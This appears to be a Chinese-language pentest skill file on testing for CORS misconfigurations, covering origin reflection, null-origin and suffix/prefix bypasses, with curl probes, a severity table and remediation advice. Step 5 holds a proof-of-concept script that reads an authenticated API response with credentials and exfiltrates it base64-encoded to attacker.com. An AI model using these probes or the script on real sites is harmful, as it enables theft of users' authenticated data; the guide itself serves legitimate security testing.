---
name: cross_origin_policy_abuse
description: CORS 错误配置测试，涵盖来源反射、空来源和凭据泄露
---

# CORS 错误配置

跨源资源共享（CORS）的错误配置允许攻击者控制的来源读取 API 和已认证端点的敏感响应。

## 攻击面

**高价值目标**
- 返回用户数据、令牌或 PII 的 REST/GraphQL API
- 带有 `Access-Control-Allow-Credentials: true` 的已认证端点
- 暴露在互联网上的内部/预发布 API

**常见错误配置**
- 反射 `Origin` 头且允许凭据
- 接受 `Access-Control-Allow-Origin: null`
- 通配符 `*` 与凭据同时使用（浏览器会阻止此行为，但需检查代理的异常情况）
- 部分匹配的来源验证（例如，`evil-target.com` 绕过 `target.com` 后缀检查）
- 域名前缀匹配绕过：`targetevilsite.com`

## 测试方法

### 步骤 1 – 基线请求
```
curl -s -I -H "Origin: https://attacker.com" https://target.com/api/profile
```
检查 `Access-Control-Allow-Origin: https://attacker.com` 是否被反射。

### 步骤 2 – 凭据检查
```
curl -s -I -H "Origin: https://attacker.com" https://target.com/api/profile
```
如果同时存在以下两项，则可被利用：
- `Access-Control-Allow-Origin: https://attacker.com`
- `Access-Control-Allow-Credentials: true`

### 步骤 3 – 空来源测试
```
curl -s -I -H "Origin: null" https://target.com/api/profile
```
空来源可以通过沙箱化 iframe 触发。

### 步骤 4 – 子域名 / 前缀绕过
尝试以下来源：
- `https://target.com.attacker.com`
- `https://attackertarget.com`
- `https://sub.target.com`（如果子域名受信任但其中某个已被攻陷）

### 步骤 5 – 漏洞利用 PoC
```html
<script>
fetch("https://target.com/api/profile", {credentials: "include"})
  .then(r => r.text())
  .then(d => fetch("https://attacker.com/log?d=" + btoa(d)));
</script>
```

## 严重程度评估

| 条件 | 严重程度 |
|-----------|----------|
| 已认证的敏感数据随反射的来源和凭据一同返回 | 严重 |
| 内部 API 可从互联网访问且使用通配符 | 高 |
| 仅限未认证的端点 | 低 |

## 修复建议

- 维护一个明确的允许来源白名单；切勿盲目反射 `Origin` 头
- 切勿将 `Access-Control-Allow-Origin: *` 与 `Access-Control-Allow-Credentials: true` 同时使用
- 对于需要凭据的请求，拒绝 `null` 来源
